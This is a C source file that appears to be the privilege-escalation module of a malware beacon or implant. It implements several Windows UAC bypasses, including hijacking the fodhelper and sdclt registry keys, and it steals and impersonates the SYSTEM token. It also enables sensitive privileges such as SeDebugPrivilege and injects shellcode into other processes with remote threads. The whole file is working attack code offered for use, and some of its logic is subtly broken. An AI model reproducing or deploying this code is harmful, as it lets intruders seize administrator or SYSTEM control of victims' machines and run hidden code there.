/*
 * privilege.c — Privilege Escalation
 * UAC bypass, token manipulation, SeDebugPrivilege
 */

#include "beacon.h"

// ─── UAC Bypass ───────────────────────────────────────────────

int uac_bypass_cmstp(void) {
    // CMSTP UAC bypass
    char cmd[1024];
    sprintf(cmd, "cmstp.exe /s \"%s\\uac.inf\"", g_temp_path);
    return system(cmd) == 0 ? 1 : 0;
}

int uac_bypass_diskcleanup(void) {
    // Disk Cleanup UAC bypass
    char cmd[1024];
    sprintf(cmd, "cleanmgr.exe /sagerun:64");
    return system(cmd) == 0 ? 1 : 0;
}

int uac_bypass_fodhelper(void) {
    // Fodhelper UAC bypass
    HKEY hKey;
    char cmd[1024];
    char exe_path[MAX_PATH];
    GetModuleFileNameA(NULL, exe_path, MAX_PATH);
    
    sprintf(cmd, "cmd.exe /c %s", exe_path);
    
    // Set registry keys
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
                       "Software\\Classes\\ms-settings\\shell\\open\\command",
                       0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, NULL, 0, REG_SZ, (BYTE*)cmd, (DWORD)strlen(cmd) + 1);
        RegCloseKey(hKey);
    }
    
    // Trigger
    system("fodhelper.exe");
    return 1;
}

int uac_bypass_sdclt(void) {
    // SDCLT UAC bypass
    HKEY hKey;
    char cmd[1024];
    char exe_path[MAX_PATH];
    GetModuleFileNameA(NULL, exe_path, MAX_PATH);
    
    sprintf(cmd, "cmd.exe /c %s", exe_path);
    
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
                       "Software\\Microsoft\\Windows\\CurrentVersion\\App Paths\\sdclt.exe",
                       0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, NULL, 0, REG_SZ, (BYTE*)cmd, (DWORD)strlen(cmd) + 1);
        RegCloseKey(hKey);
    }
    
    system("sdclt.exe /kickoff");
    return 1;
}

// ─── Token Manipulation ───────────────────────────────────────

HANDLE get_system_token(void) {
    HANDLE hToken = NULL;
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, 4); // SYSTEM PID
    if (hProcess) {
        OpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_QUERY, &hToken);
        CloseHandle(hProcess);
    }
    return hToken;
}

int impersonate_system(void) {
    HANDLE hToken = get_system_token();
    if (!hToken) return 0;
    
    // Duplicate token
    HANDLE hDupToken;
    if (DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation,
                         TokenPrimary, &hDupToken)) {
        // Impersonate
        if (ImpersonateLoggedOnUser(hDupToken)) {
            CloseHandle(hDupToken);
            CloseHandle(hToken);
            return 1;
        }
        CloseHandle(hDupToken);
    }
    CloseHandle(hToken);
    return 0;
}

int enable_privilege(const char* privilege_name) {
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        return 0;
    }
    
    LUID luid;
    if (!LookupPrivilegeValueA(NULL, privilege_name, &luid)) {
        CloseHandle(hToken);
        return 0;
    }
    
    TOKEN_PRIVILEGES tp = {0};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    
    int result = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hToken);
    return result ? 1 : 0;
}

int enable_debug_privilege(void) {
    return enable_privilege("SeDebugPrivilege");
}

int enable_backup_privilege(void) {
    return enable_privilege("SeBackupPrivilege");
}

int enable_restore_privilege(void) {
    return enable_privilege("SeRestorePrivilege");
}

int enable_takeownership_privilege(void) {
    return enable_privilege("SeTakeOwnershipPrivilege");
}

// ─── Process Injection with Elevated Token ───────────────────

int inject_with_system_token(DWORD pid, const unsigned char* shellcode, int size) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return 0;
    
    LPVOID remote_mem = VirtualAllocEx(hProcess, NULL, size,
                                       MEM_RESERVE | MEM_COMMIT,
                                       PAGE_EXECUTE_READWRITE);
    if (!remote_mem) {
        CloseHandle(hProcess);
        return 0;
    }
    
    SIZE_T bytes_written;
    WriteProcessMemory(hProcess, remote_mem, shellcode, size, &bytes_written);
    
    // Create thread with system token
    HANDLE hSystemToken = get_system_token();
    if (hSystemToken) {
        HANDLE hDupToken;
        if (DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation,
                             TokenPrimary, &hDupToken)) {
            // Create process with this token instead of remote thread
            CloseHandle(hDupToken);
        }
        CloseHandle(hSystemToken);
    }
    
    // Fallback to remote thread
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                       (LPTHREAD_START_ROUTINE)remote_mem,
                                       NULL, 0, NULL);
    if (hThread) {
        WaitForSingleObject(hThread, INFINITE);
        CloseHandle(hThread);
    }
    
    CloseHandle(hProcess);
    return 1;
}

// ─── Registry Permissions ─────────────────────────────────────

int set_registry_permissions(HKEY hKey, const char* subkey) {
    // Set full access for current user
    char key_path[256];
    sprintf(key_path, "%s\\%s", hKey == HKEY_LOCAL_MACHINE ? "HKLM" : "HKCU", subkey);
    
    char cmd[1024];
    sprintf(cmd, "icacls %s /grant %s:F", key_path, getenv("USERNAME"));
    return system(cmd) == 0 ? 1 : 0;
}
